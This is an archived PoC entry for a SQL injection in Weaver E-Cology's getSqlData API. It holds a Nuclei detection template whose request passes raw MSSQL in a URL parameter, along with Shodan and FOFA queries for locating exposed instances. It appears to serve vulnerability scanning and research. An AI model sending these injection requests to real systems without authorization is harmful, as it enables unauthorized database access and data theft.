---
title: 'weaver-ecology-getsqldata-sqli: Weaver E-Cology `getsqldata` - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: weaver
product: Weaver E-Cology
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/weaver-ecology-getsqldata-sqli.yaml
biupoc_url: https://poc.biu.life/ti/TvbVOIuKY2x-QeSLAyw-x3CMkspnIkrWEbyYouDp8Ngazlxj0Klm-zS63IMeExSgwUv0eweDWEigFxyWIuGA6UbuJn0INzb8O8nLq5b4lo6416Gy
references:
- https://vulncheck.com/advisories/fanwei-ecology-sql-injection
- https://www.cnblogs.com/pursue-security/p/17677247.html
- https://github.com/emadshanab/goby-poc1/blob/goby-poc/weaver_OA_E_Cology_getSqlData_SQL_injection_vulnerability.json
- https://stack.chaitin.com/poc/detail/284
- https://viz.greynoise.io/tags/weaver-ecology-getsqldata-sqli-exploit-attempt
---

# weaver-ecology-getsqldata-sqli: Weaver E-Cology `getsqldata` - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/TvbVOIuKY2x-QeSLAyw-x3CMkspnIkrWEbyYouDp8Ngazlxj0Klm-zS63IMeExSgwUv0eweDWEigFxyWIuGA6UbuJn0INzb8O8nLq5b4lo6416Gy) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Weaver E-Cology
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

When the getSqlData interface of the Panwei e-cology OA system uses the mssql database, the built-in SQL statements are not spliced strictly, resulting in a SQL injection vulnerability.

## PoC

```yaml
id: weaver-ecology-getsqldata-sqli

info:
  name: Weaver E-Cology `getsqldata` - SQL Injection
  author: SleepingBag945
  severity: high
  description: |
    When the getSqlData interface of the Panwei e-cology OA system uses the mssql database, the built-in SQL statements are not spliced strictly, resulting in a SQL injection vulnerability.
  reference:
    - https://github.com/Wrin9/weaverOA_sql_RCE/blob/14cca7a6da7a4a81e7c7a7016cb0da75b8b290bc/weaverOA_sql_injection_POC_EXP.py#L46
  classification:
    cpe: cpe:2.3:a:weaver:e-cology:*:*:*:*:*:*:*:*
    cwe-id: CWE-89
  metadata:
    verified: true
    max-request: 2
    shodan-query: ecology_JSessionid
    fofa-query: app="泛微-协同办公OA"
    product: e-cology
    vendor: weaver
  tags: ecology,weaver,oa,sqli,vuln

variables:
  num: "999999999"

http:
  - method: GET
    path:
      - "{{BaseURL}}/Api/portal/elementEcodeAddon/getSqlData?sql=select%20substring(sys.fn_sqlvarbasetostr(hashbytes('MD5','{{num}}')),3,32)"
      - "{{BaseURL}}/Api/portal/elementEcodeAddon/getSqlData?sql="

    stop-at-first-match: true
    matchers:
      - type: word
        part: body
        words:
          - '{{md5(num)}}'

      - type: word
        part: body
        words:
          - '{"api_status":'
          - '"status":true}'
        condition: and
# digest: 4b0a00483046022100b44064e8546fe4d011f6052b52c1aaa657a312f31e96735f3ffd55df9d754159022100adf14eb0b8538859bf2f8ff0859e119934abd630abfd513ab795fff3b1efb5bd:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_weaver-ecology-getsqldata-sqli-weaver-e-cology-getsqldata-sql-injection.yaml`](../../pocs/2025/2025_weaver-ecology-getsqldata-sqli-weaver-e-cology-getsqldata-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/weaver-ecology-getsqldata-sqli.yaml
- https://vulncheck.com/advisories/fanwei-ecology-sql-injection
- https://www.cnblogs.com/pursue-security/p/17677247.html
- https://github.com/emadshanab/goby-poc1/blob/goby-poc/weaver_OA_E_Cology_getSqlData_SQL_injection_vulnerability.json
- https://stack.chaitin.com/poc/detail/284
- https://viz.greynoise.io/tags/weaver-ecology-getsqldata-sqli-exploit-attempt
